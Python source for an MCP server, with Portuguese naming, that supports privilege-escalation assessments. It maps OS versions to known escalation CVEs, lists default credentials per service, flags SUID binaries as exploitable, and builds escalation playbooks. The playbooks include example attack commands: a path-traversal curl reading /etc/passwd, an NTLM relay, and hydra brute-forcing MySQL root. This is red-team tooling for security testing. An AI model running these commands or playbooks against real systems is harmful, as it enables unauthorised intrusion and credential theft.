"""
MCP Server — Escalação de Privilégios
Análise de vetores de escalação, credenciais padrão, kernel exploits e playbooks.
Protocolo: stdio (sem rede, sem HTTP).
"""
from __future__ import annotations
try:
    from mcp.server.fastmcp import FastMCP
except (ImportError, ModuleNotFoundError):
    from mcp.server.mcpserver import MCPServer as FastMCP
from app.red_team_engine import assess_privesc_paths, MITRE_TECHNIQUES

server = FastMCP("datasec-privesc")

KERNEL_EXPLOITS = {
    "centos 7": [
        {"cve": "CVE-2021-4034", "nome": "PwnKit (pkexec)", "probabilidade": "alta",
         "descricao": "Polkit pkexec LPE — funciona em CentOS 7 sem patch"},
        {"cve": "CVE-2021-3156", "nome": "Baron Samedit (sudo)", "probabilidade": "alta",
         "descricao": "Heap overflow no sudo — versões < 1.9.5p2"},
        {"cve": "CVE-2022-0847", "nome": "Dirty Pipe", "probabilidade": "media",
         "descricao": "Escrita arbitrária em pipe — kernel 5.8+"},
    ],
    "centos 8": [
        {"cve": "CVE-2021-4034", "nome": "PwnKit (pkexec)", "probabilidade": "alta",
         "descricao": "Polkit pkexec LPE"},
        {"cve": "CVE-2022-0847", "nome": "Dirty Pipe", "probabilidade": "alta",
         "descricao": "Kernel 5.8+ — CentOS 8 Stream usa kernels afetados"},
    ],
    "ubuntu": [
        {"cve": "CVE-2021-4034", "nome": "PwnKit", "probabilidade": "alta",
         "descricao": "pkexec universal LPE"},
        {"cve": "CVE-2021-3493", "nome": "OverlayFS", "probabilidade": "media",
         "descricao": "Ubuntu-specific overlayfs LPE — kernels < 5.11"},
        {"cve": "CVE-2023-2640", "nome": "GameOver(lay)", "probabilidade": "alta",
         "descricao": "Ubuntu overlayfs — sem patch até 23.04"},
    ],
    "windows 10": [
        {"cve": "CVE-2021-1732", "nome": "Win32k EoP", "probabilidade": "media",
         "descricao": "Escalação via driver Win32k"},
        {"cve": "CVE-2021-36934", "nome": "HiveNightmare/SeriousSAM", "probabilidade": "alta",
         "descricao": "Leitura do SAM sem privilégio — builds 1809+"},
        {"cve": "CVE-2022-21882", "nome": "Win32k EoP", "probabilidade": "media",
         "descricao": "Escalação de privilégio via Win32k"},
    ],
    "windows 11": [
        {"cve": "CVE-2022-21882", "nome": "Win32k EoP", "probabilidade": "media",
         "descricao": "Escalação de privilégio via driver Win32k"},
        {"cve": "CVE-2024-30088", "nome": "NtQueryInformationToken EoP", "probabilidade": "media",
         "descricao": "Escalação via kernel — Windows 11 sem patch"},
    ],
    "windows server 2019": [
        {"cve": "CVE-2021-36934", "nome": "HiveNightmare", "probabilidade": "alta",
         "descricao": "Leitura do SAM/SYSTEM sem admin"},
        {"cve": "CVE-2020-1472", "nome": "ZeroLogon", "probabilidade": "alta",
         "descricao": "Netlogon EoP — compromisso do DC"},
        {"cve": "CVE-2021-42278", "nome": "noPac/sAMAccountName", "probabilidade": "alta",
         "descricao": "Escalação de Domain User a Domain Admin"},
    ],
}

DEFAULT_CREDS = {
    "ssh": [
        {"usuario": "root", "senha": "root", "risco": "critical"},
        {"usuario": "admin", "senha": "admin", "risco": "critical"},
        {"usuario": "ubuntu", "senha": "ubuntu", "risco": "high"},
        {"usuario": "test", "senha": "test", "risco": "high"},
    ],
    "mysql": [
        {"usuario": "root", "senha": "(vazio)", "risco": "critical"},
        {"usuario": "root", "senha": "root", "risco": "critical"},
        {"usuario": "admin", "senha": "admin", "risco": "critical"},
        {"usuario": "mysql", "senha": "mysql", "risco": "high"},
    ],
    "rdp": [
        {"usuario": "Administrator", "senha": "password", "risco": "critical"},
        {"usuario": "admin", "senha": "admin", "risco": "critical"},
    ],
    "smb": [
        {"usuario": "administrator", "senha": "password", "risco": "critical"},
        {"usuario": "guest", "senha": "(vazio)", "risco": "high"},
    ],
    "http": [
        {"usuario": "admin", "senha": "admin", "risco": "high"},
        {"usuario": "admin", "senha": "password", "risco": "high"},
        {"usuario": "root", "senha": "toor", "risco": "medium"},
    ],
}


@server.tool()
def avaliar_escalacao(
    services: list[dict],
    findings: list[dict],
) -> list[dict]:
    """Avalia vetores de escalação de privilégios com base em serviços e achados."""
    paths = assess_privesc_paths(services, findings)
    return [
        {
            "host": p.host,
            "nivel_atual": p.current_level,
            "nivel_alvo": p.target_level,
            "metodo": p.method,
            "servico": p.service,
            "cve": p.cve,
            "probabilidade": p.probability,
            "mitre": p.mitre_technique,
            "descricao_mitre": MITRE_TECHNIQUES.get(p.mitre_technique, {}).get("description", ""),
        }
        for p in paths
    ]


@server.tool()
def mapear_suid_sgid(nmap_output: str, target: str) -> dict:
    """Analisa saída de nmap/scripts para identificar binários SUID/SGID que podem ser explorados."""
    import re
    suid_binaries = []

    for line in nmap_output.split("\n"):
        lower = line.lower()
        if "suid" in lower or "setuid" in lower or "sgid" in lower or "setgid" in lower:
            match = re.search(r"(/\S+)", line)
            if match:
                binary = match.group(1)
                exploitavel = binary.split("/")[-1] in (
                    "find", "vim", "python", "python3", "perl", "ruby",
                    "bash", "nmap", "less", "more", "nano", "cp", "mv",
                    "pkexec", "mount", "umount", "su", "sudo",
                )
                suid_binaries.append({
                    "caminho": binary,
                    "exploitavel": exploitavel,
                    "metodo": f"GTFOBins — {binary.split('/')[-1]}" if exploitavel else "Requer análise",
                })

    gtfobins_comuns = [
        "/usr/bin/find", "/usr/bin/vim", "/usr/bin/python3",
        "/usr/bin/perl", "/usr/bin/nmap", "/usr/bin/pkexec",
    ]

    return {
        "host": target,
        "total_suid": len(suid_binaries),
        "exploitaveis": [b for b in suid_binaries if b["exploitavel"]],
        "todos": suid_binaries,
        "gtfobins_verificar": gtfobins_comuns,
    }


@server.tool()
def analisar_credenciais_padrao(services: list[dict]) -> list[dict]:
    """Verifica quais serviços podem ter credenciais padrão conhecidas."""
    resultados = []

    for svc in services:
        svc_name = svc.get("service", "")
        host = svc.get("host", "")
        port = svc.get("port", 0)

        creds = DEFAULT_CREDS.get(svc_name, [])
        if not creds and port == 22:
            creds = DEFAULT_CREDS.get("ssh", [])
        elif not creds and port == 3306:
            creds = DEFAULT_CREDS.get("mysql", [])
        elif not creds and port == 3389:
            creds = DEFAULT_CREDS.get("rdp", [])
        elif not creds and port in (80, 443, 8080, 8443):
            creds = DEFAULT_CREDS.get("http", [])

        if creds:
            resultados.append({
                "host": host,
                "servico": svc_name,
                "porta": port,
                "credenciais_padrao": creds,
                "recomendacao": f"Testar credenciais padrão em {svc_name}:{port} com hydra ou medusa",
                "mitre": "T1110.001",
            })

    return resultados


@server.tool()
def avaliar_kernel_exploits(host_info: dict) -> list[dict]:
    """Com base no SO identificado, sugere kernel exploits para escalação de privilégios."""
    resultados = []

    for ip, info in host_info.items():
        os_str = (info.get("os", "") or "").lower()
        nome = info.get("fqdn") or info.get("hostname") or ip
        exploits = []

        for key, exps in KERNEL_EXPLOITS.items():
            if key in os_str:
                exploits.extend(exps)

        if not exploits and "linux" in os_str:
            exploits = KERNEL_EXPLOITS.get("centos 7", [])
        elif not exploits and "windows" in os_str:
            exploits = KERNEL_EXPLOITS.get("windows 10", [])

        if exploits:
            resultados.append({
                "host": ip,
                "nome": nome,
                "so_detectado": info.get("os", ""),
                "exploits_sugeridos": exploits,
                "total": len(exploits),
            })

    return resultados


@server.tool()
def gerar_roteiro_escalacao(
    services: list[dict],
    findings: list[dict],
    host_info: dict | None = None,
) -> list[dict]:
    """Gera roteiro passo a passo de escalação de privilégios para cada host."""
    if host_info is None:
        host_info = {}

    paths = assess_privesc_paths(services, findings)
    roteiros: dict[str, dict] = {}

    for p in paths:
        if p.host not in roteiros:
            hi = host_info.get(p.host, {})
            roteiros[p.host] = {
                "host": p.host,
                "nome": hi.get("fqdn") or hi.get("hostname") or p.host,
                "so": hi.get("os", ""),
                "passos": [],
            }

        roteiros[p.host]["passos"].append({
            "ordem": len(roteiros[p.host]["passos"]) + 1,
            "de": p.current_level,
            "para": p.target_level,
            "metodo": p.method,
            "cve": p.cve,
            "probabilidade": p.probability,
            "ferramenta_sugerida": _sugerir_ferramenta(p),
            "comando_exemplo": _exemplo_comando(p),
        })

    return list(roteiros.values())


def _sugerir_ferramenta(p) -> str:
    method_lower = p.method.lower()
    if "ssh" in method_lower:
        return "ssh / ssh-keygen"
    if "smb" in method_lower or "ntlm" in method_lower:
        return "impacket-secretsdump / crackmapexec"
    if "rce" in method_lower or "apache" in method_lower:
        return "curl / metasploit"
    if "mysql" in method_lower:
        return "mysql-client / hydra"
    return "metasploit / searchsploit"


def _exemplo_comando(p) -> str:
    method_lower = p.method.lower()
    if "ssh" in method_lower and p.cve:
        return f"searchsploit {p.cve}"
    if "ntlm" in method_lower:
        return "impacket-ntlmrelayx -t <target> -smb2support"
    if "apache" in method_lower and p.cve:
        return f"curl --path-as-is 'http://<target>/cgi-bin/.%2e/.%2e/etc/passwd'"
    if "mysql" in method_lower:
        return "hydra -l root -P wordlist.txt <target> mysql"
    return f"searchsploit {p.cve or p.method[:30]}"


if __name__ == "__main__":
    server.run(transport="stdio")
